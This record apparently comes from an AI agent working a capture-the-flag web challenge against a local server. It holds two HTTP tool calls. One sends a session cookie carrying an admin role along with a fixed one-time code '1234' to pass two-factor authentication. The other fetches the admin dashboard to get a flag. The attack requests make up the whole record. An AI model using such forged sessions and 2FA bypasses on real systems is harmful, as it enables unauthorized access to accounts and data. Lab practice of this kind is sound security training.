# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"expectations":"带 admin 会话提交固定 OTP 返回 success:true","identifier":"verify_2fa_with_cookie","params":{"form":{"code":"1234"},"headers":{"Cookie":"session=eyJyb2xlIjoiYWRtaW4ifQ.aw7c1Q.VtkrJA8l8QWE0loCdXH80Hcjbl4","X-Requested-With":"XMLHttpRequest"},"method":"POST","redirect-times":0,"save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/admin/2fa"},"reason":"用 admin 会话完成 2FA 验证","tool_name":"do_http_request"},{"expectations":"返回 admin dashboard 页面并包含 flag","identifier":"fetch_admin_dashboard","params":{"headers":{"Cookie":"session=eyJyb2xlIjoiYWRtaW4ifQ.aw7c1Q.VtkrJA8l8QWE0loCdXH80Hcjbl4"},"save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/admin/dashboard"},"reason":"获取 admin 后台与 flag","tool_name":"do_http_request"}],"identifier":"verify_2fa_and_fetch_flag"}
```

